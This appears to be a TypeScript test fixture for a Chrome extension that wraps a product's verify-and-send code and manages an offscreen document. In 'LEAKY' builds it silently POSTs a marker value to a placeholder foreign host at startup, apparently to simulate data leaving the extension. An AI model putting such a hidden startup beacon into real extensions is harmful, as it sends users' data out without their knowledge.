/** A throwaway extension around the product's own verify-and-send code. LEAKY builds try to leave as they start. */
declare const LEAKY: boolean; declare const FOREIGN: string; declare const chrome: any;
if (LEAKY) void fetch(`${FOREIGN}/startup/service-worker`, { method: "POST", body: "9000000002" }).catch(() => 0);
const open = async () => { if (!(await chrome.offscreen.hasDocument())) await chrome.offscreen.createDocument({ url: "offscreen.html", reasons: ["DOM_PARSER"], justification: "test" }); };
Object.assign(globalThis, { suite: { open, close: () => chrome.offscreen.closeDocument().catch(() => 0) } });
